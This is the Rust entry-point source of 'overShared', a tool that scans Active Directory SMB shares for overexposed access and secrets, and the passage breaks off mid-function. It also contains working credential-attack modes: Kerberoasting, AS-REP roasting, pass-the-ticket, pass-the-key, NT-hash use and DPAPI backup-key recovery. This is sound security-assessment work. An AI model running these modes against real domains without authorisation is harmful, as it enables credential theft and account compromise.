//! overShared CLI entry point.

use anyhow::Context;
use clap::Parser;
use log::{info, warn};
use rayon::prelude::*;
use std::time::Duration;

use overshared::analysis::{self, AnalysisConfig};
use overshared::cli::Cli;
use overshared::content_rules;
use overshared::crawl;
use overshared::diff;
use overshared::discovery;
use overshared::dpapi_online;
use overshared::dpapi_resolve;
use overshared::insights;
use overshared::model::{Computer, FileEntry, RiskLevel, ScanResults, SecretFinding, Share};
use overshared::posture;
use overshared::ratelimit::RateLimiter;
use overshared::report;
use overshared::resume;
use overshared::smb::{self, SmbCredentials};

fn now() -> String {
    chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

fn main() -> anyhow::Result<()> {
    env_logger::Builder::from_default_env()
        .filter_level(log::LevelFilter::Info)
        .format_timestamp(None)
        .init();

    let cli = Cli::parse();

    // Kerberoasting is a distinct mode: enumerate SPN accounts, roast them, write the hashes, done.
    if cli.kerberoast {
        return run_kerberoast(&cli);
    }
    // AS-REP roasting: enumerate pre-auth-disabled accounts and roast them (no creds needed to roast).
    if cli.asrep_roast {
        return run_asrep_roast(&cli);
    }
    // Delegation discovery: enumerate accounts configured for Kerberos delegation.
    if cli.delegation {
        return run_delegation(&cli);
    }

    let started = now();

    let pool = rayon::ThreadPoolBuilder::new()
        .num_threads(cli.threads.max(1))
        .build()
        .context("building thread pool")?;

    // Stages 1â€“3c: gather computers, shares, crawled files, and the secrets extracted from them â€”
    // offline from a local path, or over SMB (discovery â†’ reachability â†’ enumerate â†’ crawl â†’
    // extract). Secret extraction happens inside the gather step so the crawl checkpoint can
    // persist each host's recovered secrets (the in-session file bytes are never serialized).
    let (computers, shares, files, mut secrets) = match cli.local_path.clone() {
        Some(lp) => gather_local(&cli, &pool, &lp),
        None => gather_smb(&cli, &pool)?,
    };
    if !secrets.is_empty() {
        let n_plain = secrets.iter().filter(|s| s.decrypted).count();
        info!(
            "recovered {} secret(s) ({} plaintext) from crawled files",
            secrets.len(),
            n_plain
        );
    }

    // 3d. DPAPI auto-resolution: harvest crawled master-key files + a supplied credential to
    // decrypt DPAPI-encrypted findings (RDP / PSCredential blobs) in place. No-op without a
    // credential or a crawled master-key file.
    if !cli.no_secrets && !secrets.is_empty() {
        let cred = dpapi_resolve::DpapiCred {
            sid_override: cli.dpapi_sid.clone(),
            password: load_password(&cli)?,
            nt_hash: nt_hash_bytes(&cli),
        };
        // Local pass: harvest master-key files and unseal what the supplied credential can. The
        // summary is logged only when a credential was actually supplied (otherwise a bare harvest
        // count reads like a failed decrypt the operator never asked for).
        let (mut resolver, mut stats) = dpapi_resolve::build_resolver(&files, &cred);
        if cred.has_secret() {
            stats.decrypted = dpapi_resolve::apply_resolver(&resolver, &mut secrets);
            if stats.harvested > 0 || stats.decrypted > 0 {
                info!(
                    "DPAPI: harvested {} master-key file(s), unsealed {}, decrypted {} finding(s)",
                    stats.harvested, stats.unsealed, stats.decrypted
                );
            }
        }

        // 3e. Online (domain-wide) recovery (roadmap M-v2.3): for master keys no local credential
        // unsealed, ask the DC to decrypt their domain-backup key via MS-BKRP RESTORE.
        if cli.dpapi_backupkey {
            match online_dpapi_auth(&cli)? {
                Some(auth) => {
                    let pending = dpapi_resolve::pending_domain_keys(&files, &resolver);
                    if pending.is_empty() {
                        info!("DPAPI/BKRP: no unresolved domain-backed master keys to recover");
                    } else {
                        match dpapi_online::recover(&auth, &pending) {
                            Ok(recovered) => {
                                let extra = dpapi_resolve::apply_recovered(
                                    &mut resolver,
                                    &recovered,
                                    &mut secrets,
                                );
                                info!(
                                    "DPAPI/BKRP: DC recovered {} of {} master key(s), decrypted {extra} more finding(s)",
                                    recovered.len(),
                                    pending.len()
                                );
                            }
                            Err(e) => warn!("DPAPI/BKRP online recovery failed: {e:#}"),
                        }
                    }
                }
                None => warn!(
                    "--dpapi-backupkey needs --dc (the DC's Kerberos host/FQDN), --username, --password and --domain"
                ),
            }
        }
    }

    // 4. Analyze.
    let mut acfg = AnalysisConfig::default();
    if let Some(extra) = cli.extra_trustees.as_deref() {
        acfg.extra_trustees = extra
            .split(',')
            .map(|s| s.trim().to_lowercase())
            .filter(|s| !s.is_empty())
            .collect();
    }
    let mut findings = analysis::analyze(&shares, &acfg);
    let exposure = analysis::analyze_secret_exposure(&shares, &secrets, &acfg);
    if !exposure.is_empty() {
        info!(
            "{} credential-exposure finding(s) (secret in broadly-readable share)",
            exposure.len()
        );
    }
    findings.extend(exposure);
    let tamper = analysis::analyze_writable_exposure(&shares, &files, &acfg);
    if !tamper.is_empty() {
        info!(
            "{} writable-exposure finding(s) (executable/script in a broadly-writable share)",
            tamper.len()
        );
    }
    findings.extend(tamper);
    let data_exp = analysis::analyze_data_exposure(&shares, &files, &acfg);
    if !data_exp.is_empty() {
        info!(
            "{} high-value data-exposure finding(s) (bulk-sensitive share readable by a broad trustee)",
            data_exp.len()
        );
    }
    findings.extend(data_exp);
    info!("{} finding(s)", findings.len());

    // 4b. Content-rule hunting beside the typed parsers (roadmap M-v2.2): built-in rules plus an
    // optional user TOML ruleset (`--rules`), skippable with `--no-content-rules`.
    let content_matches = if cli.no_content_rules {
        Vec::new()
    } else {
        let mut ruleset = sm_secrets::rules::RuleSet::builtin();
        if let Some(path) = cli.rules.as_deref() {
            match std::fs::read_to_string(path) {
                Ok(text) => match sm_secrets::rules::RuleSet::from_toml(&text) {
                    Ok(user) => {
                        let n = user.len();
                        ruleset.merge(user);
                        info!("loaded {n} content rule(s) from {}", path.display());
                    }
                    Err(e) => warn!("ignoring --rules {}: {e}", path.display()),
                },
                Err(e) => warn!("reading --rules {}: {e}", path.display()),
            }
        }
        let matches = pool.install(|| {
            content_rules::scan_files(&files, &ruleset, content_rules::DEFAULT_MAX_RULE_FILE)
        });
        if !matches.is_empty() {
            info!(
                "{} content-rule match(es) from {} rule(s)",
                matches.len(),
                ruleset.len()
            );
        }
        matches
    };

    // 5. Report.
    let results = ScanResults {
        domain: cli.domain.clone(),
        computers,
        shares,
        files,
        findings,
        secrets,
        content_matches,
        started,
        finished: now(),
    };

    // Load the diff baseline BEFORE writing output: `--diff` may point at the same directory as
    // `--output`, and `write_all` would otherwise overwrite the baseline results.json with this
    // scan, turning the diff into current-vs-current. A missing/unreadable baseline is downgraded
    // to a skipped-diff warning here (never fatal).
    let diff_baseline = cli
        .diff
        .as_deref()
        .and_then(|p| match diff::load_baseline(p) {
            Ok(base) => Some(base),
            Err(e) => {
                warn!("scan diff skipped: {e:#}");
                None
            }
        });

    // Compute insights once and share it across the report, the CSV rollups, the posture score,
    // and the exec summary (the O(n) insight/fingerprint pass must not run more than once).
    let insights = insights::compute(&results);

    report::write_all(&cli.output, &results, &insights).context("writing report")?;

    // Optional legacy-compatible export.
    match cli.compat.as_deref() {
        None => {}
        Some("phs") => {
            report::compat::write_phs(&cli.output, &results).context("writing PHS-compat CSVs")?;
            info!("wrote legacy PHS-compatible CSVs");
        }
        Some(other) => warn!("unknown --compat mode '{other}' (supported: phs); skipping"),
    }

    // Optional BloodHound CE OpenGraph export of the share edges (roadmap B1).
    if cli.bloodhound {
        match report::write_bloodhound(&cli.output, &results) {
            Ok((n, e)) => info!(
                "wrote BloodHound OpenGraph ({n} node(s), {e} edge(s)) to {}",
                cli.output.join("bloodhound.json").display()
            ),
            Err(e) => warn!("writing BloodHound export failed: {e:#}"),
        }
    }

    // Share-exposure posture score + executive summary (roadmap D1). The score trend is the delta
    // against the diff baseline when one was supplied.
    let posture = posture::score(&insights);
    let trend = diff_baseline.as_ref().map(|base| {
        let base_score = posture::score(&insights::compute(base)).score;
        i16::from(posture.score) - i16::from(base_score)
    });
    let exec_md = posture::exec_summary(&posture, &insights, trend);
    let exec_path = cli.output.join("exec-summary.md");
    if let Err(e) = std::fs::write(&exec_path, &exec_md) {
        warn!("writing {}: {e}", exec_path.display());
    }

    // Optional drift diff against the previously-loaded baseline. The baseline was already loaded
    // above (a missing one is reported there); an error here is a genuine write failure, not a skip.
    if let Some(base) = &diff_baseline {
        if let Err(e) = run_scan_diff(base, &cli.output, &results) {
            warn!("writing scan diff failed: {e:#}");
        }
    }

    println!("{}", posture::console_line(&posture, trend));
    print_risk_summary(&results);
    println!(
        "Done. {} finding(s), {} secret(s). Output written to {}",
        results.findings.len(),
        results.secrets.len(),
        cli.output.display()
    );

    // CI gate: exit non-zero when findings meet the requested severity threshold.
    if cli.fail_on.is_triggered(&results.findings) {
        warn!(
            "--fail-on {:?}: matching finding(s) present; exiting with status 2",
            cli.fail_on
        );
        std::process::exit(2);
    }
    Ok(())
}

/// Print a one-glance risk summary to the terminal so an operator does not have to open the
/// report to triage: severity breakdown, secrets, interesting files, and the most-exposed trustee.
fn print_risk_summary(r: &ScanResults) {
    let (mut high, mut write, mut read) = (0usize, 0usize, 0usize);
    for f in &r.findings {
        match f.risk {
            RiskLevel::HighRisk => high += 1,
            RiskLevel::ExcessiveWrite => write += 1,
            RiskLevel::ExcessiveRead => read += 1,
        }
    }
    let plaintext = r.secrets.iter().filter(|s| s.decrypted).count();
    let interesting = r.files.iter().filter(|f| f.interesting).count();

    // Most-exposed named trustee (by number of findings), ignoring the synthetic "(any)".
    let mut counts: std::collections::HashMap<&str, usize> = std::collections::HashMap::new();
    for f in &r.findings {
        if f.identity != "(any)" {
            *counts.entry(f.identity.as_str()).or_default() += 1;
        }
    }
    let top = counts.into_iter().max_by_key(|(_, n)| *n);

    println!(
        "Risk: {high} high-risk, {write} excessive-write, {read} excessive-read | \
         {} secret(s) ({plaintext} plaintext) | {interesting} interesting file(s)",
        r.secrets.len(),
    );
    if let Some((ident, n)) = top {
        println!("Most-exposed trustee: '{ident}' ({n} share finding(s))");
    }
}

/// Compute and persist a share-exposure drift diff of the current scan against a pre-loaded
/// baseline (read before `write_all`, so pointing `--diff` at the `--output` dir is safe). Writes
/// `scan-diff.json` + `scan-diff.csv` into `output` and prints a one-line summary.
fn run_scan_diff(
    base: &ScanResults,
    output: &std::path::Path,
    results: &ScanResults,
) -> anyhow::Result<()> {
    use std::io::Write;

    let d = diff::diff(base, results);

    let json_path = output.join("scan-diff.json");
    let jf = std::fs::File::create(&json_path)
        .with_context(|| format!("creating {}", json_path.display()))?;
    let mut w = std::io::BufWriter::new(jf);
    serde_json::to_writer_pretty(&mut w, &d)
        .with_context(|| format!("writing {}", json_path.display()))?;
    // Flush explicitly so a late I/O error (e.g. disk full) is surfaced, not swallowed on drop.
    w.flush()
        .with_context(|| format!("flushing {}", json_path.display()))?;

    let csv_path = output.join("scan-diff.csv");
    if let Err(e) = std::fs::write(&csv_path, d.to_csv()) {
        // Keep the two artifacts consistent: if the CSV write fails after the JSON succeeded,
        // remove the now-orphaned JSON so a consumer never reads a stale/half-written diff set.
        let _ = std::fs::remove_file(&json_path);
        return Err(anyhow::Error::new(e).context(format!("writing {}", csv_path.display())));
    }

    println!("{}", d.summary_line());
    if d.is_unchanged() {
        println!("No share-exposure drift since {}.", base.finished);
    } else {
        info!("wrote scan diff to {}", json_path.display());
    }
    Ok(())
}

/// Build the interesting-file matcher, folding in any operator-supplied `--interesting-ext` /
/// `--interesting-name` patterns (comma-separated).
fn build_matcher(cli: &Cli) -> crawl::InterestingMatcher {
    let split = |o: &Option<String>| -> Vec<String> {
        o.as_deref()
            .map(|s| {
                s.split(',')
                    .map(|x| x.trim().to_string())
                    .filter(|x| !x.is_empty())
                    .collect()
            })
            .unwrap_or_default()
    };
    let ext = split(&cli.interesting_ext);
    let name = split(&cli.interesting_name);
    if ext.is_empty() && name.is_empty() {
        crawl::InterestingMatcher::default()
    } else {
        crawl::InterestingMatcher::with_custom(&ext, &name)
    }
}

/// Offline gather: crawl a local directory as a single pseudo-share (no network).
fn gather_local(
    cli: &Cli,
    pool: &rayon::ThreadPool,
    lp: &std::path::Path,
) -> (
    Vec<Computer>,
    Vec<Share>,
    Vec<FileEntry>,
    Vec<SecretFinding>,
) {
    let share_name = lp
        .file_name()
        .map(|s| s.to_string_lossy().to_string())
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "LOCAL".to_string());
    let mut computer = Computer::new("localhost");
    computer.reachable_445 = true;
    let share = Share {
        computer: "localhost".to_string(),
        name: share_name.clone(),
        path: Some(lp.to_string_lossy().to_string()),
        remark: Some("local path (offline scan)".to_string()),
        acls: Vec::new(),
    };
    let files = if cli.no_crawl {
        Vec::new()
    } else {
        let ccfg = crawl::CrawlConfig {
            max_depth: cli.max_depth,
            max_files_per_share: cli.max_files,
            ..Default::default()
        };
        let matcher = build_matcher(cli);
        pool.install(|| crawl::crawl_local(lp, "localhost", &share_name, &ccfg, &matcher))
    };
    info!(
        "local scan of {}: {} file(s)/folder(s)",
        lp.display(),
        files.len()
    );
    let secrets = scan_for_secrets(cli, pool, &files);
    (vec![computer], vec![share], files, secrets)
}

/// Extract secrets from a set of crawled files (bounded reads), honoring `--no-secrets`. Runs on
/// the configured rayon pool. The single place secret extraction is invoked, so every gather path
/// (local, OS-UNC crawl, pure-Rust per-host crawl) parses identically.
fn scan_for_secrets(
    cli: &Cli,
    pool: &rayon::ThreadPool,
    files: &[FileEntry],
) -> Vec<SecretFinding> {
    if cli.no_secrets || files.is_empty() {
        Vec::new()
    } else {
        pool.install(|| {
            overshared::secrets::scan_files(files, overshared::secrets::DEFAULT_MAX_SECRET_FILE)
        })
    }
}

/// Build the DC auth for online DPAPI recovery (`--dpapi-backupkey`) from the CLI, or `None` when
/// the required `--dc`/`--domain`/`--username`/`--password` are not all present.
fn online_dpapi_auth(cli: &Cli) -> anyhow::Result<Option<dpapi_online::DcAuth>> {
    let (Some(dc), Some(realm), Some(user)) = (
        cli.dc.as_deref().filter(|s| !s.is_empty()),
        cli.domain.as_deref().filter(|s| !s.is_empty()),
        cli.username.as_deref().filter(|s| !s.is_empty()),
    ) else {
        return Ok(None);
    };
    let Some(password) = load_password(cli)? else {
        return Ok(None);
    };
    // Bare account name (drop a DOMAIN\ prefix or @REALM suffix).
    let user = user.rsplit('\\').next().unwrap_or(user);
    let user = user.split('@').next().unwrap_or(user);
    Ok(Some(dpapi_online::DcAuth {
        dc: dc.to_string(),
        realm: realm.to_string(),
        username: user.to_string(),
        password,
    }))
}

/// SMB gather: AD/host discovery â†’ TCP/445 reachability â†’ share+ACL enumeration â†’ crawl.
/// Resolve the password from `--password` or the first line of `--password-file`.
fn load_password(cli: &Cli) -> anyhow::Result<Option<String>> {
    match (cli.password.clone(), cli.password_file.as_deref()) {
        (Some(p), _) => Ok(Some(p)),
        (None, Some(path)) => Ok(Some(
            std::fs::read_to_string(path)
                .with_context(|| format!("reading password file {}", path.display()))?
                .lines()
                .next()
                .unwrap_or("")
                .to_string(),
        )),
        (None, None) => Ok(None),
    }
}

/// Acquire a Kerberos TGT for `--kerberos` from `--username`/`--password` against the realm
/// (`--domain`) via the KDC (`--dc`, else `--target`). Returns a reusable [`KerberosAuth`] that
/// mints a `cifs/<host>` ticket per target. The username is reduced to its bare account
/// (`DOMAIN\user` / `user@REALM` both accepted).
fn build_kerberos_auth(
    cli: &Cli,
    password: Option<&str>,
) -> anyhow::Result<smb::pure::KerberosAuth> {
    // The KDC (to mint service tickets) is needed on every Kerberos path.
    let kdc = cli
        .dc
        .as_deref()
        .or(cli.target.as_deref())
        .filter(|k| !k.is_empty())
        .ok_or_else(|| anyhow::anyhow!("--kerberos requires --dc (the KDC) or --target"))?;

    // Pass-the-ticket: a .kirbi supplies the TGT directly (realm/user come from it) — no password,
    // no AS-REQ.
    if let Some(ticket_path) = cli.ticket.as_deref() {
        let raw = std::fs::read(ticket_path)
            .with_context(|| format!("reading ticket file {}", ticket_path.display()))?;
        let tgt = sm_krb::parse_kirbi(&raw)
            .map_err(|e| anyhow::anyhow!("parsing .kirbi {}: {e}", ticket_path.display()))?;
        info!(
            "pass-the-ticket: loaded TGT for {}@{} from {}",
            tgt.client,
            tgt.realm,
            ticket_path.display()
        );
        return Ok(smb::pure::KerberosAuth::from_tgt(tgt, kdc));
    }

    // Both the pass-the-key and password paths need the realm and the (bare) account name.
    let realm = cli
        .domain
        .as_deref()
        .filter(|d| !d.is_empty())
        .ok_or_else(|| {
            anyhow::anyhow!("--kerberos requires --domain (the Kerberos realm, e.g. lab.local)")
        })?;
    let user_raw = cli
        .username
        .as_deref()
        .filter(|u| !u.is_empty())
        .ok_or_else(|| anyhow::anyhow!("--kerberos requires --username"))?;
    // Bare account name: drop a DOMAIN\ prefix or an @REALM suffix if present.
    let user = user_raw.rsplit('\\').next().unwrap_or(user_raw);
    let user = user.split('@').next().unwrap_or(user);

    // Pass-the-key: a dumped AES key stands in for the password (still one AS-REQ).
    if let Some(aes_hex) = cli.aes_key.as_deref() {
        let key = parse_aes_key(aes_hex)?;
        return smb::pure::KerberosAuth::acquire_with_key(kdc, realm, user, key);
    }

    // Password path: obtain a fresh TGT with an AS-REQ.
    let password =
        password.ok_or_else(|| anyhow::anyhow!("--kerberos requires --password (to get a TGT)"))?;
    smb::pure::KerberosAuth::acquire(kdc, realm, user, password)
}

/// Parse an `--aes-key` hex string (whitespace ignored) into a Kerberos AES key — 16 bytes (32 hex)
/// for AES128, 32 bytes (64 hex) for AES256.
fn parse_aes_key(hex: &str) -> anyhow::Result<sm_krb::Key> {
    let cleaned: String = hex.chars().filter(|c| !c.is_whitespace()).collect();
    if !cleaned.len().is_multiple_of(2) {
        anyhow::bail!("--aes-key has an odd number of hex digits");
    }
    let bytes = (0..cleaned.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&cleaned[i..i + 2], 16))
        .collect::<Result<Vec<u8>, _>>()
        .map_err(|_| anyhow::anyhow!("--aes-key is not valid hex"))?;
    let etype = match bytes.len() {
        16 => sm_krb::Etype::Aes128CtsHmacSha1_96,
        32 => sm_krb::Etype::Aes256CtsHmacSha1_96,
        n => anyhow::bail!("--aes-key must be 32 hex (AES128) or 64 hex (AES256), got {n} bytes"),
    };
    sm_krb::Key::new(etype, bytes).map_err(|e| anyhow::anyhow!("invalid AES key: {e}"))
}

/// Kerberoast mode: LDAP-enumerate accounts with an SPN, request a service ticket for each with the
/// Kerberos TGT, extract the crackable `$krb5tgs$` hash, and write them to `<output>/kerberoast.txt`
/// (also echoed to stdout). Runs instead of the share scan.
/// Choose the LDAP discovery transport from the CLI flags: a pure-Rust Kerberos GSS-SPNEGO sealed
/// bind over 389 when `--ldap-seal` is set, else the `ldap3` backend (plaintext 389 or `--ldaps`).
fn discovery_transport(cli: &Cli) -> discovery::ldap::DiscoveryTransport {
    if cli.ldap_seal {
        discovery::ldap::DiscoveryTransport::GssSeal
    } else {
        discovery::ldap::DiscoveryTransport::Ldap3 {
            tls: discovery::ldap::LdapTls {
                ldaps: cli.ldaps,
                insecure: cli.ldap_insecure,
            },
        }
    }
}

fn run_kerberoast(cli: &Cli) -> anyhow::Result<()> {
    let dc = cli
        .dc
        .as_deref()
        .or(cli.target.as_deref())
        .filter(|d| !d.is_empty())
        .ok_or_else(|| {
            anyhow::anyhow!("--kerberoast requires --dc (the domain controller / KDC)")
        })?;
    let password = load_password(cli)?;

    // The Kerberos TGT that mints each roast ticket (password / --ticket / --aes-key).
    let kerb = build_kerberos_auth(cli, password.as_deref()).context("Kerberos authentication")?;

    // Enumerate SPN-bearing user accounts over LDAP (same bind as computer discovery).
    let accounts = discovery::ldap::discover_spn_accounts(
        dc,
        cli.domain.as_deref(),
        cli.base_dn.as_deref(),
        cli.username.as_deref(),
        password.as_deref(),
        discovery_transport(cli),
    )
    .context("LDAP SPN enumeration")?;
    info!("kerberoast: {} account(s) with an SPN", accounts.len());

    let realm = kerb.realm().to_string();
    let mut hashes = Vec::new();
    for acct in &accounts {
        // One ticket per account suffices to crack its password; use its first SPN.
        let spn = &acct.spns[0];
        match kerb.ticket_for_spn(spn) {
            Ok(st) => match sm_krb::krb5tgs_hash(&st.ticket, &acct.sam_account_name, &realm, spn) {
                Ok(h) => {
                    info!("roasted {} ({spn})", acct.sam_account_name);
                    hashes.push(h);
                }
                Err(e) => warn!("{} ({spn}): hash extract: {e}", acct.sam_account_name),
            },
            Err(e) => warn!("{} ({spn}): {e}", acct.sam_account_name),
        }
    }

    std::fs::create_dir_all(&cli.output)
        .with_context(|| format!("creating {}", cli.output.display()))?;
    let path = cli.output.join("kerberoast.txt");
    let body = if hashes.is_empty() {
        String::new()
    } else {
        format!("{}\n", hashes.join("\n"))
    };
    std::fs::write(&path, body).with_context(|| format!("writing {}", path.display()))?;
    info!(
        "kerberoast: wrote {} hash(es) to {}",
        hashes.len(),
        path.display()
    );
    for h in &hashes {
        println!("{h}");
    }
    Ok(())
}

/// Delegation discovery mode: LDAP-enumerate accounts configured for Kerberos delegation and write
/// them to `<output>/delegation.txt` (also echoed to stdout, one `name<TAB>kind<TAB>targets` row).
fn run_delegation(cli: &Cli) -> anyhow::Result<()> {
    let dc = cli
        .dc
        .as_deref()
        .or(cli.target.as_deref())
        .filter(|d| !d.is_empty())
        .ok_or_else(|| anyhow::anyhow!("--delegation requires --dc (the domain controller)"))?;
    if cli.domain.as_deref().filter(|d| !d.is_empty()).is_none() {
        anyhow::bail!("--delegation requires --domain (the AD domain)");
    }
    let password = load_password(cli)?;

    let accounts = discovery::ldap::discover_delegation(
        dc,
        cli.domain.as_deref(),
        cli.base_dn.as_deref(),
        cli.username.as_deref(),
        password.as_deref(),
        discovery_transport(cli),
    )
    .context("LDAP delegation enumeration")?;
    info!(
        "delegation: {} account(s) configured for delegation",
        accounts.len()
    );

    let mut lines = Vec::new();
    for a in &accounts {
        let targets = a.targets.join(",");
        info!(
            "delegation: {} ({}){}",
            a.sam_account_name,
            a.kind.label(),
            if targets.is_empty() {
                String::new()
            } else {
                format!(" -> {targets}")
            }
        );
        lines.push(format!(
            "{}\t{}\t{}",
            a.sam_account_name,
            a.kind.label(),
            targets
        ));
    }

    std::fs::create_dir_all(&cli.output)
        .with_context(|| format!("creating {}", cli.output.display()))?;
    let path = cli.output.join("delegation.txt");
    let body = if lines.is_empty() {
        String::new()
    } else {
        format!("{}\n", lines.join("\n"))
    };
    std::fs::write(&path, body).with_context(|| format!("writing {}", path.display()))?;
    info!(
        "delegation: wrote {} row(s) to {}",
        lines.len(),
        path.display()
    );
    for l in &lines {
        println!("{l}");
    }
    Ok(())
}

/// AS-REP roast mode: LDAP-enumerate `DONT_REQ_PREAUTH` accounts, send a bare AS-REQ to each, and
/// write the crackable `$krb5asrep$` hashes to `<output>/asrep_roast.txt` (also echoed to stdout).
/// The roast needs no credentials; the LDAP bind (for enumeration) uses `--username`/`--password`.
fn run_asrep_roast(cli: &Cli) -> anyhow::Result<()> {
    let dc = cli
        .dc
        .as_deref()
        .or(cli.target.as_deref())
        .filter(|d| !d.is_empty())
        .ok_or_else(|| {
            anyhow::anyhow!("--asrep-roast requires --dc (the domain controller / KDC)")
        })?;
    let realm = cli
        .domain
        .as_deref()
        .filter(|d| !d.is_empty())
        .ok_or_else(|| anyhow::anyhow!("--asrep-roast requires --domain (the Kerberos realm)"))?;
    let password = load_password(cli)?;

    // Targets: a supplied username list (no LDAP, no creds), else LDAP-enumerated pre-auth-disabled
    // accounts.
    let accounts = if let Some(list) = cli.userlist.as_deref() {
        let text = std::fs::read_to_string(list)
            .with_context(|| format!("reading userlist {}", list.display()))?;
        // Strip a leading UTF-8 BOM (Windows editors / PowerShell `Set-Content -Encoding utf8`
        // emit one). `\u{feff}` is not whitespace, so `trim()` leaves it and it would otherwise
        // corrupt the first line (a leading comment escapes the `#` filter; a username is mangled).
        let text = text.strip_prefix('\u{feff}').unwrap_or(&text);
        let users: Vec<String> = text
            .lines()
            .map(|l| l.trim())
            .filter(|l| !l.is_empty() && !l.starts_with('#'))
            .map(|l| l.to_string())
            .collect();
        info!(
            "asrep-roast: {} username(s) from {}",
            users.len(),
            list.display()
        );
        users
    } else {
        let found = discovery::ldap::discover_no_preauth_accounts(
            dc,
            cli.domain.as_deref(),
            cli.base_dn.as_deref(),
            cli.username.as_deref(),
            password.as_deref(),
            discovery_transport(cli),
        )
        .context("LDAP pre-auth-disabled enumeration")?;
        info!(
            "asrep-roast: {} account(s) with pre-auth disabled",
            found.len()
        );
        found
    };

    let mut hashes = Vec::new();
    for sam in &accounts {
        match sm_krb::as_rep_roast(dc, realm, sam) {
            Ok((etype, cipher)) => {
                match sm_krb::krb5asrep_hash(etype, sam, &realm.to_uppercase(), &cipher) {
                    Ok(h) => {
                        info!("asrep-roasted {sam} (etype {etype})");
                        hashes.push(h);
                    }
                    Err(e) => warn!("{sam}: hash extract: {e}"),
                }
            }
            Err(e) => warn!("{sam}: AS-REP roast: {e}"),
        }
    }

    std::fs::create_dir_all(&cli.output)
        .with_context(|| format!("creating {}", cli.output.display()))?;
    let path = cli.output.join("asrep_roast.txt");
    let body = if hashes.is_empty() {
        String::new()
    } else {
        format!("{}\n", hashes.join("\n"))
    };
    std::fs::write(&path, body).with_context(|| format!("writing {}", path.display()))?;
    info!(
        "asrep-roast: wrote {} hash(es) to {}",
        hashes.len(),
        path.display()
    );
    for h in &hashes {
        println!("{h}");
    }
    Ok(())
}

/// Parse the 16-byte NT/MD4 hash from `--nt-hash` (`LM:NT` or a bare 32-hex NT hash) for DPAPI
/// pass-the-hash key derivation. Returns `None` for anything that is not a 16-byte hex value.
fn nt_hash_bytes(cli: &Cli) -> Option<Vec<u8>> {
    let raw = cli.nt_hash.as_deref()?;
    let nt = raw.rsplit(':').next().unwrap_or(raw).trim();
    if nt.len() != 32 {
        return None;
    }
    (0..nt.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(nt.get(i..i + 2)?, 16).ok())
        .collect()
}

#[allow(clippy::type_complexity)]
fn gather_smb(
    cli: &Cli,
    pool: &rayon::ThreadPool,
) -> anyhow::Result<(
    Vec<Computer>,
    Vec<Share>,
    Vec<FileEntry>,
    Vec<SecretFinding>,
)> {
    // 1. Build the target computer list.
    let mut computers: Vec<Computer> = if cli.target.is_some() || cli.host_file.is_some() {
        discovery::targets_from_list(cli.target.as_deref(), cli.host_file.as_deref())
            .context("reading target list")?
    } else if let Some(dc) = cli.dc.as_deref() {
        discovery::ldap::discover_computers(
            dc,
            cli.domain.as_deref(),
            cli.base_dn.as_deref(),
            cli.username.as_deref(),
            cli.password.as_deref(),
            discovery_transport(cli),
        )
        .context("AD computer discovery")?
    } else {
        anyhow::bail!("provide --target / --host-file, --local-path, or --dc with --domain");
    };
    info!("discovered {} computer(s)", computers.len());

    // 2. Filter to hosts reachable on TCP/445.
    let timeout = Duration::from_millis(cli.timeout_ms);
    if cli.no_port_filter {
        for c in &mut computers {
            c.reachable_445 = true;
        }
    } else {
        computers = discovery::filter_reachable(pool, computers, timeout);
    }
    let reachable: Vec<Computer> = computers
        .iter()
        .filter(|c| c.reachable_445)
        .cloned()
        .collect();
    info!("{} host(s) reachable on 445", reachable.len());

    // 3. Enumerate shares + ACLs.
    let password = load_password(cli)?;
    // Kerberos (`--kerberos`): acquire one TGT up front (a single AS-REQ) and reuse it to mint a
    // `cifs/<host>` service ticket per target, so no password crosses the SMB wire. When active it
    // drives both the enumerate and crawl paths via the pure-Rust backend.
    let kerb: Option<smb::pure::KerberosAuth> =
        if cli.kerberos || cli.ticket.is_some() || cli.aes_key.is_some() {
            Some(build_kerberos_auth(cli, password.as_deref()).context("Kerberos authentication")?)
        } else {
            None
        };
    let creds = SmbCredentials {
        domain: cli.domain.clone(),
        username: cli.username.clone(),
        password: password.clone(),
        nt_hash: cli.nt_hash.clone(),
        force_pure: cli.pure,
    };
    // Decide, from the same routing as the enumerator, whether to crawl over the pure-Rust SMB
    // session (explicit creds / --pure) or fall back to the OS UNC layer (caller-context backends).
    // Kerberos crawls over its own ticket path, so it leaves this `None`.
    let pure_crawl_cred = if kerb.is_some() {
        None
    } else {
        smb::pure_crawl_credential(&creds).context("selecting crawl identity")?
    };
    let enumerator: Box<dyn smb::ShareEnumerator> = if let Some(ka) = &kerb {
        Box::new(smb::pure::PureRustEnumerator::new_kerberos(ka.clone()))
    } else {
        smb::make_enumerator(creds).context("selecting SMB backend")?
    };
    info!("SMB backend: {}", enumerator.backend_name());

    // Optional connection-rate throttle shared across all workers (0 = unlimited).
    let limiter = RateLimiter::per_second(cli.rate_limit);
    if cli.rate_limit > 0.0 {
        info!(
            "rate limit: {:.3} new SMB connection(s)/sec",
            cli.rate_limit
        );
    }

    // Optional enumeration checkpoint: skip hosts already enumerated in a previous run and append
    // each host's shares as it completes, so an interrupted scan can resume cheaply.
    let checkpoint = match cli.resume.as_deref() {
        Some(path) => resume::Checkpoint::open(path)
            .with_context(|| format!("opening resume checkpoint {}", path.display()))?,
        None => resume::Checkpoint::disabled(),
    };
    if checkpoint.cached_count() > 0 {
        info!(
            "resume: {} host(s) already enumerated, skipping",
            checkpoint.cached_count()
        );
    }

    // Crawl-phase checkpoint (sibling `<--resume>.crawl` file): per-host crawled files + the
    // secrets extracted from them, so a resumed scan skips re-crawling a completed host while still
    // reporting its secrets. Scoped to the pure-Rust crawl path (below).
    let crawl_ckpt = match cli.resume.as_deref() {
        Some(path) => {
            let cp = resume::crawl_path(path);
            resume::CrawlCheckpoint::open(&cp)
                .with_context(|| format!("opening crawl resume checkpoint {}", cp.display()))?
        }
        None => resume::CrawlCheckpoint::disabled(),
    };
    if crawl_ckpt.cached_count() > 0 {
        info!(
            "resume: {} host(s) already crawled, skipping crawl + secret extraction",
            crawl_ckpt.cached_count()
        );
    }

    let shares: Vec<Share> = pool.install(|| {
        reachable
            .par_iter()
            .flat_map(|c| {
                // Already enumerated on a previous run: reuse the checkpointed shares, no connect.
                if let Some(cached) = checkpoint.cached_shares(&c.name) {
                    return cached;
                }
                limiter.acquire();
                match enumerator.enumerate(&c.name) {
                    Ok(s) => {
